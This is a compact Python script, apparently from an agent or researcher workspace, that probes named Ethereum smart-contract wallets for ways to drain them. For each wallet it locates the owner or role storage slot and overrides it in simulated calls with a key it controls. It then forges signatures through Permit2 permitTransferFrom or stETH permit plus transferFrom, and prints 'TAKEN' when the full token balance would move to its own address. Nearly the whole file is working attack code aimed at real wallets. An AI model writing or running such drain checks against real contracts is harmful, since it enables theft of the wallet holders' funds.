import sys
ARGS=sys.argv[1:];sys.argv=['x','']
src=open('/home/user/workspace/repo/.amp/in/orb-backup/trust/w6.py').read().split("if __name__")[0];exec(src)
import json
OW='0x828f86bc497849043d6ddfc9a72ec3aee18f15df';SCH='0x0618275ceadd535c315eba326a8cde50aa1f3382';ROLE='c9a4a6cd676ac95ddb937b6c21090ec28bc76d3ad271bd20e0e812676784c901'
def scheme():
    for w in('0x60330141cf5911c14cdb400b7ad400b3c3dfdc7a','0x454bc12c00ad723f93d7c79cdc0e97b5f9ca5ec1','0xbfb3b7390eab60705e3689dc1f971ac59326f123','0xdc206fda0b55dbf109e93937c31394fc20c980b7','0xb0b929571985d6bb8d0cf6d18faf14f0c6f0e276','0x5772e60d62f0d670d0523d516cd47419fe832e47','0xc25ee4ab32e412a4c0972dce8e093bddae6d14ce','0x1c4a02fec7bc0c17cbc4084b362b192e12171196'):
        s='0x'+ec(w,'0x'+sel('securitySchemeAddress()'))[-40:];o='0x'+ec(s,'0x'+sel('owner()'))[-40:];im='0x'+rpc('eth_getStorageAt',[w,'0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc',hex(B)])[-40:]
        print('--',w[:10],'scheme',s,'owner',o,'impl',im,flush=True)
        if s==SCH: usdc(w,lambda k:{},None,OW,lambda k:(SCH,a_('0xd1801851'+ROLE+'0'*64)+pad(k)))
def e9b():usdc('0xe9b725010a9e419412ed67d0fa5f3a5f40159d32',lambda k:{},None,OW,lambda k:(SCH,a_('0xd1801851'+ROLE+'0'*64)+pad(k)))
def m79():
    w='0x79630c1fd0f72cdc50075fcdd0c9af4e09e510ae';role=a_('0xe2f4eaae4a9751e85a3e4a7b9587827a877f29914755229b07a7b2da98285f70')
    n=int(ec(w,'0x'+sel('getRoleMemberCount(bytes32)')+role.hex()),16);print('79630c1f signers',[ '0x'+ec(w,'0x'+cd('getRoleMember(bytes32,uint256)',['bytes32','uint256'],[role,i]).hex())[-40:] for i in range(n)],'admin',ec(w,'0x'+sel('defaultAdmin()'))[-40:])
    usdc(w,lambda k:{w:{'stateDiff':{'0x'+keccak(pad(k)+keccak(role+W(15))).hex():one}}},None)
def p2(w,t,ovf,bind=lambda h:h):
    """anyone submits Permit2.permitTransferFrom for a holder that approved Permit2; Permit2 asks the holder's isValidSignature"""
    P2='0x000000000022d473030f116ddee9f6b43ac78ba3';amt=bal(t,w);dl=ts+3600;nn=987654321
    print('allowance to Permit2',ec(t,'0x'+cd('allowance(address,address)',['address','address'],[w,P2]).hex())[-20:])
    TP=keccak(b'TokenPermissions(address token,uint256 amount)');TH=keccak(b'PermitTransferFrom(TokenPermissions permitted,address spender,uint256 nonce,uint256 deadline)TokenPermissions(address token,uint256 amount)')
    D=a_(ec(P2,'0x'+sel('DOMAIN_SEPARATOR()')));h=keccak(b'\x19\x01'+D+keccak(TH+keccak(TP+pad(t)+W(amt))+pad(X)+W(nn)+W(dl)))
    ty='((address,uint256),uint256,uint256)';mk=lambda k:bytes.fromhex(sel(f'permitTransferFrom({ty},(address,uint256),address,bytes)'))+encode([ty,'(address,uint256)','address','bytes'],[((t,amt),nn,dl),(X,amt),w,sign(k,bind(h))])
    R={'w':w,'t':t,'amt':amt,'n':1,'b0':bal(t,X)};final=(t,cd('balanceOf(address)',['address'],[X]))
    for nm,k,o in(('take',K[0],True),('other',K[1],True),('real',K[0],False)):
        ov={X:{'code':seq([(P2,mk(k))],final)}}
        if o:ov.update(ovf(addr(K[0])))
        R[nm]=ov;R['r_'+nm]=ec(X,'0x00000000',ov)
    ok=R['r_take'][:3]!='ERR' and int(R['r_take'],16)-R['b0']==amt;R['ok']=ok
    print(w[:10],'Permit2',amt,'TAKEN' if ok else R['r_take'][:120],'| another key:',R['r_other'][:110],'| not listed:',R['r_real'][:110],flush=True)
    if ok:OUT[w]=R
def ownslot(w,o):
    for s in list(range(12))+[int('9016d09d72d40fdae2fd8ceac6b6234c7706214fd39c1cd1e609a0528c199300',16),int('8be0079c531659141344cd1fd0a4f28419497f9722a3daafe3b4186f6b6457e0',16)]:
        v=int(rpc('eth_getStorageAt',[w,hex(s),hex(B)]),16)
        for sh in(0,8,16,96):
            if (v>>sh)&(2**160-1)==int(o,16):return s,v,sh
def own(w,fn,*r):
    o='0x'+ec(w,'0x'+sel('owner()'))[-40:];x=ownslot(w,o);print('--',w[:10],'owner',o,'code',len(rpc('eth_getCode',[o,hex(B)]))//2-1,'slot',x and hex(x[0]),flush=True)
    s,v,sh=x;ovf=lambda k:{w:{'stateDiff':{'0x'+W(s).hex():'0x'+W(v&~((2**160-1)<<sh)|int(k,16)<<sh).hex()}}};fn(w,*r,ovf) if r else fn(w,ovf,None)
def b49(): own('0xb49781e8c39c75f413c1178f395bf68b0bee8d00',p2,'0x00000000efe302beaa2b3e6e1b18d08d69a9012a')
def c09(): own('0x0c0988e882ceffff0f8da4a645759265d2ca51a5',usdc)
def ac7():
    ST='0xae7ab96520de3a18e5e111b5eaab095312d7fe84';w='0x0ac7b11449e3ffc2137dccb8371ebcee275e3aaf';amt=bal(ST,w);dl=ts+3600
    n=int(ec(ST,'0x'+cd('nonces(address)',['address'],[w]).hex()),16);D=a_(ec(ST,'0x'+sel('DOMAIN_SEPARATOR()')))
    h=keccak(b'\x19\x01'+D+keccak(keccak(b'Permit(address owner,address spender,uint256 value,uint256 nonce,uint256 deadline)')+encode(['address','address','uint256','uint256','uint256'],[w,X,amt,n,dl])))
    o='0x'+ec(w,'0x'+sel('owner()'))[-40:];x=ownslot(w,o);print('owner',o,'slot',x and x[0],'flag',rpc('eth_getStorageAt',[w,'0x4',hex(B)]))
    s_,v,sh=x;ovf=lambda k:{w:{'stateDiff':{'0x'+W(s_).hex():'0x'+W(v&~((2**160-1)<<sh)|int(k,16)<<sh).hex()}}}
    R={'w':w,'t':ST,'amt':amt,'n':1,'b0':bal(ST,X)};final=(ST,cd('balanceOf(address)',['address'],[X]))
    for nm,k,oo in(('take',K[0],True),('other',K[1],True),('real',K[0],False)):
        g=rsv(k,h);ov={X:{'code':seq([(ST,cd('permit(address,address,uint256,uint256,uint8,bytes32,bytes32)',['address','address','uint256','uint256','uint8','bytes32','bytes32'],[w,X,amt,dl,g[0],g[1],g[2]])),(ST,cd('transferFrom(address,address,uint256)',['address','address','uint256'],[w,X,amt]))],final)}}
        if oo:ov.update(ovf(addr(K[0])))
        R[nm]=ov;R['r_'+nm]=ec(X,'0x00000000',ov)
    ok=R['r_take'][:3]!='ERR' and abs(int(R['r_take'],16)-R['b0']-amt)<=2;R['ok']=ok;print(w[:10],'stETH',amt,'TAKEN' if ok else R['r_take'][:120],'| other',R['r_other'][:100],'| not listed',R['r_real'][:100])
    if ok:OUT[w]=R
def set0():
    w='0x00000000046534fc66d46673efd54583bf8f38cd';ro=keccak(b'SOLVER_ROLE');base=int('02dd7bc7dec4dceedda775e58dd541e08a116c6c53815c0bd028192f7b626800',16);so=pad('0x705b622f58d542c0a67c89559a318eb54debe342')
    for bs in(base,0,1,2,3,4,5):
        e='0x'+keccak(so+keccak(ro+W(bs))).hex();v=rpc('eth_getStorageAt',[w,e,hex(B)])
        if int(v,16):print('role base',hex(bs));break
    usdc(w,lambda k:{w:{'stateDiff':{'0x'+keccak(pad(k)+keccak(ro+W(bs))).hex():one}}},None)
def thirdw():
    exec(open('/home/user/workspace/repo/.amp/in/orb-backup/trust/w5.py').read().split("if __name__")[0],globals())
    for w in('0x1de7fc9c3e34f1b3ad1261b898bd5212e147628a','0x7ff15e6412e2f32644cdd8921627ba27c5a803fd','0xcd646a9095dac794db453e616a17e8dfe0265b80','0xd8279d07f291e125e9f9b8d2560120350763afbc','0xf28f6d582b29d26f3e99c67110324e35c1e273de'):
        r=tw(w,U)
        if r['ok']:OUT[w]=r
if __name__=='__main__':
    for i in ARGS:
        try:globals()[i]()
        except Exception as e:print('FAIL',i,type(e).__name__,str(e)[:300])
        yaml.safe_dump(OUT,open('/tmp/w9/w7-%s.yaml'%'-'.join(ARGS),'w'))
